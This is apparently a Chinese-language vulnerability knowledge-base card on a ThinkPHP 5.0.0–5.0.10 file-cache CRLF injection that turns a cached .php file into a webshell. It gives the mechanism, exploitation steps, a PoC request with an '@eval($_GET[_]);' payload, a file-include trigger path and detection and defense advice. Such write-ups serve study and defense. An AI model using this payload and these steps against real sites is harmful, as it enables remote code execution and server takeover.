---
id: web-php-framework-thinkphp50-cache-set-crlf-php-file-injection
title: ThinkPHP 5.0.0-5.0.10 文件缓存 CRLF 注入：用户值写入 Cache::set 后突破 serialize 包裹，缓存 PHP 文件变 webshell
type: scenario
domain: web
path: web/php/framework
technique: thinkphp50-cache-set-crlf-php-file-injection
tags:
- php
- thinkphp
- framework
- rce
- cache
- file-write
- crlf-injection
- webshell
cve: []
severity: high
confidence: medium
status: verified
affected_versions: ThinkPHP 5.0.0 - 5.0.10
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V926
  verified_at: '2026-11-17T21:13:33+08:00'
  notes: 已对照原文（xz 8868，TP5 漏洞分析 RCE2）全文与 17-24 号图核对：图17-22 的 Cache::set→init→connect→File 实例化→getCacheKey（md5 前2位子目录、后缀 .php）与卡一致；图24 断点显示 $value="\r\n@eval($_GET[_]);//"、$data="<?php\n//".sprintf('%012d',$expire).$data."\n?>" 后 file_put_contents，与卡的原理与文件格式完全一致。原文 RCE2『影响版本 5.0.0 - 5.0.10』明确，affected_versions 已正确。md5('name')=b068931cc450442b63f5b3d276ea4297 已实测。dedup 仅自身 exact，其余（TP6 cachestore php://filter、TP6 flysystem、memcached CRLF、TP3.2 cache 选项）均为 related 非同机制。未验证点：原文仅演示到缓存文件生成（含 s:24 长度与 20 字符 payload 的原文自相矛盾），未演示最终访问/include 执行，卡已标 confidence medium 并给出 Lang/Config load 包含前提；未在真实环境复现。
url: /docs/web/php/framework/web-php-framework-thinkphp50-cache-set-crlf-php-file-injection/
draft: false
kb_aliases:
- ThinkPHP 5.0 缓存 getshell
- Cache::set 缓存注入
- 缓存文件 CRLF 注入
- TP5.0.10 缓存写马
- think\cache\driver\File::set 注入
---

## 一句话结论

当 ThinkPHP 5.0.0–5.0.10 的应用把用户可控字符串作为值传入文件缓存 `Cache::set($name, $value)` 时，`think\cache\driver\File::set` 会先 `serialize($value)` 再拼进 `<?php` 头的缓存文件；在值中注入 `%0d%0a` 与 `//` 可让换行结束文件头后的注释行，使 `@eval(...)` 这类代码裸奔在缓存 PHP 文件里，缓存文件被 Web 访问或被文件包含点 include 时即执行。

## 原理

- **缓存文件生成流程**：`think\cache\driver\File::set()` 中 `$filename = $this->getCacheKey($name)`，`$data = serialize($value)`（开启 `data_compress` 时先 gzcompress），随后拼成 `$data = "<?php\n//" . sprintf('%012d', $expire) . $data . "\n?>";` 再 `file_put_contents($filename, $data)`。
- **文件名可预测**：`getCacheKey()` 对 `$name` 取 md5，`cache_subdir` 开启时前 2 位十六进制作子目录、其余作文件名，最后加 `.php` 后缀；默认缓存目录为项目 `runtime/cache/`。因此知道 `$name` 就能算出缓存文件路径。
- **注释行只到第一个换行**：文件头 `<?php\n//<12位过期时间>` 用 `//` 把序列化内容注释掉，但 PHP 的 `//` 注释止于换行。若 `$value` 是字符串且包含原始 `\r\n`，`serialize()` 会原样保留（`s:<len>:"...\r\n...";`），换行后的内容不再被注释。
- **`//` 收尾闭环**：payload 为 `\r\n@eval($_GET[_]);//`，写入后 `@eval($_GET[_]);` 独占一行处于可执行上下文，行尾 `//` 把序列化残留的 `";` 和结尾 `?>` 注释掉，文件仍是合法 PHP。
- **为什么需要应用 sink**：框架本身不会把请求参数直接塞进缓存；需要业务代码存在 `Cache::set('name', input('get.username'))` 这类“用户输入 → 缓存值”的写法。控制字符未被过滤是成立的根因。
- **执行环节**：缓存文件是 `.php` 且内容为顶层可执行代码；若 `runtime` 位于 Web 根目录内可直接请求，否则需要一个文件包含点（如 ThinkPHP 5.x `s` 参数调用 `\think\Lang/load`、`\think\Config/load` 的 `file` 参数）把缓存文件 include 进来。

## 触发条件

- 目标为 ThinkPHP 5.0.0–5.0.10，缓存驱动为 File（默认 cache type 为 file 时）。
- 业务代码把用户可控字符串直接作为值传入 `Cache::set`（需审计或猜测到这样的接口）。
- 注入值中的 CRLF 未被业务层过滤/转义。
- 缓存文件可被触达：`runtime` 在 Web 可访问目录内，或站点存在可控文件包含（TP5 `Lang/load`、`Config/load` 的 `file` 参数等）。

## 利用步骤

1. 源码审计/黑盒探测找到 `Cache::set($name, 用户输入)` 的调用点，确认 `$name` 固定（可预测缓存文件名）且值可控。
2. 计算缓存路径：如 `$name='name'`，`md5('name')=b068931cc450442b63f5b3d276ea4297`，`cache_subdir` 开启时为 `runtime/cache/b0/68931cc450442b63f5b3d276ea4297.php`。
3. 发送注入值：在参数中放 `%0d%0a@eval($_GET[_]);//`，触发缓存写入。
4. 打开缓存文件核对内容应为：文件头注释行、换行后的 `@eval($_GET[_]);//`、被注释的序列化残留。
5. 触发执行：直接请求缓存文件并带 `_` 参数（若可访问），或通过 `?s=index/\think\Lang/load&file=../../runtime/cache/b0/68931cc450442b63f5b3d276ea4297.php` 这类包含点 include；随后可换成写马/反弹 shell 的 payload。

## PoC

```php
// 漏洞业务代码（演示 sink）
class Test {
    public function test() {
        Cache::set("name", input("get.username"));
        return 'Cache success';
    }
}
```

```http
GET /index.php/Index/Test/test?username=%0d%0a@eval($_GET[_]);// HTTP/1.1
Host: target
```

生成的缓存文件内容：

```php
<?php
//000000000000s:24:"
@eval($_GET[_]);//";
?>
```

## 变体与关联

- [[web-php-framework-thinkphp-5x-invokefunction-captcha-rce]]：TP5.x `s` 参数任意类方法调用；其 `Lang/load`、`Config/load` 的 `file` 参数可作为本场景的包含触发点，`template\driver\file/write` 则是不经缓存直接写文件。
- [[web-php-framework-thinkphp-s-param-config-get-unauth-read]]：同属 `s` 参数类名注入的读取面。
- [[web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell]]：TP6 通过 `php://filter` 的 base64-decode 绕过同一段 `<?php //` 文件头包裹；本场景是 TP5.0 用 CRLF + `//` 绕过，可对照。
- [[web-php-framework-thinkphp32-cache-option-template-cache-include-rce]]：TP3.2 的缓存选项覆盖写入模板缓存并 include。
- 变体：值为数组时序列化串中的字符串元素同样可携带换行，注入点不限于顶层字符串；`cache_subdir`/`prefix` 配置会影响路径，需按目标配置推算。

## 检测与防御

- 检测：Web 访问日志中出现 `%0d%0a`、`\r\n@eval`、`$_GET[_]` 等特征；缓存目录出现内容含 `@eval`、`assert`、`system` 的 `.php` 文件；可用文件完整性监控覆盖 `runtime/`。
- 防御：升级到 5.0.10 以上版本；禁止把原始用户输入直接写入缓存值（白名单/转义控制字符）；将 `runtime` 移出 Web 根目录并禁止 Web 访问；关闭不必要的 `s` 兼容路由与 `Lang/load`、`Config/load` 类调用；缓存目录权限最小化。
- 响应：排查缓存目录是否落过异常 PHP 文件、Web 日志是否有换行注入特征，并按文件包含/写马路径清理。
